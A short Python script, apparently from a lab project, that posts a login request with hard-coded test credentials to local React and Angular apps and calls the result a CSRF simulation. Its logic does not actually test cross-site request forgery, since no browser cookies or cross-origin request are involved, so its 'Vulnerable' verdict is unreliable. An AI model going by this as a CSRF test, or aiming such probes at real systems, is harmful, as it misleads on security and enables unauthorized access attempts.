import requests
import argparse

# Target Configurations
TARGETS = {
    'react': 'http://localhost:3000/login',
    'angular': 'http://localhost:4200/login',
}

def csrf_attack(url, payload):
    print(f"\n⚔️  Launching CSRF (Request Forgery) Simulation on {url}...")
    print(f"📦 Payload: {payload}")
    print("-" * 50)
    
    try:
        # CSRF usually relies on cookies. We simulate a request without an anti-CSRF token.
        # Since these apps don't implement CSRF tokens, the request will "succeed" (if credentials are right).
        response = requests.post(url, json=payload, timeout=5)
        
        if response.status_code == 200:
            print(f"✅ SUCCESS (Vulnerable): Request accepted without CSRF token.")
        else:
            print(f"❌ REJECTED: Server responded with {response.status_code}")
            
        print(f"📄 Response: {response.text}")
            
    except requests.exceptions.RequestException as e:
        print(f"🚨 Network Error: {e}")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='CSRF Simulation')
    parser.add_argument('--target', '-t', choices=['react', 'angular'], default='react', help='Target Framework')
    args = parser.parse_args()
    
    url = TARGETS[args.target]
    
    # Credentials we know work (or try to guess)
    payload = {'username': 'walid', 'password': 'walid'}
    
    csrf_attack(url, payload)
